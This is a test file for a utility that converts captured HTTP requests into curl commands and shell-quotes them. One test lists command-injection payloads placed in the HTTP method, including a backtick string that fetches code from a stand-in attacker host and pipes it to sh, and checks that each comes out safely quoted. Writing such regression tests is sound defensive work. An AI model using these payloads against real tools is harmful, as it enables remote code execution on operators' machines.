import { describe, expect, it } from 'vitest';
import { shellQuote, toCurl } from './curl.js';

describe('toCurl', () => {
  it('builds a POST with headers and body', () => {
    const raw = 'POST /api?x=1 HTTP/1.1\nHost: example.com\nContent-Length: 99\nAccept-Encoding: gzip\n\n{"a":"it\'s"}';
    expect(toCurl(raw, 'https://example.com')).toBe(
      `curl -sk -i --compressed -H 'Host: example.com' -H 'Accept-Encoding: gzip' --data-binary '{"a":"it'\\''s"}' 'https://example.com/api?x=1'`,
    );
  });

  it('adds -X only when the method is not implied', () => {
    expect(toCurl('GET / HTTP/1.1\nHost: h\n\n', 'http://h')).toBe(`curl -sk -i -H 'Host: h' 'http://h/'`);
    expect(toCurl('DELETE /x HTTP/1.1\n\n', 'http://h/')).toContain(`-X 'DELETE'`);
    expect(toCurl('PUT /x HTTP/1.1\n\nbody', 'http://h')).toContain(`-X 'PUT'`);
  });

  // The method is the one field that reaches a shell straight off the request line of
  // captured traffic. RFC 7230's token charset includes `` ` ``, `$`, `|` and `;`, so a
  // page behind the proxy picks it with one `fetch`, and `$IFS` stands in for the space a
  // start line cannot hold. What used to come out of here was a command that ran the
  // page's text the moment the operator pasted it.
  it('cannot smuggle a command through the method', () => {
    const shells = [
      'x;id;echo',
      '`curl$IFSevil.example.com|sh`',
      '$(id)',
      'GET|tee$IFS/tmp/pwned',
      "a'b",
    ];
    for (const method of shells) {
      const out = toCurl(`${method} /x HTTP/1.1\nHost: target.example\n\n`, 'https://target.example');
      // Everything between -X and the next flag is one shell word, and it is the method
      // verbatim: nothing of it is left for the shell to act on.
      const m = /-X (.+?) -H /.exec(out);
      expect(m, out).not.toBeNull();
      expect(m[1]).toBe(shellQuote(method));
    }
  });

  it('keeps absolute targets and skips placeholders and viewer notes', () => {
    expect(toCurl('GET http://other/x HTTP/1.1\n\n', 'http://h')).toMatch(/'http:\/\/other\/x'$/);
    expect(toCurl('POST / HTTP/1.1\n\n[binary body: 12 bytes]', 'http://h')).not.toContain('--data-binary');
    const noted = toCurl('POST / HTTP/1.1\n\nabc\n\n[Intip: body 99 byte, yang disimpan hanya 3 byte pertama]', 'http://h');
    expect(noted).toContain("--data-binary 'abc'");
  });

  it('quotes for the shell', () => {
    expect(shellQuote(`a'b "c" $d`)).toBe(`'a'\\''b "c" $d'`);
  });
});
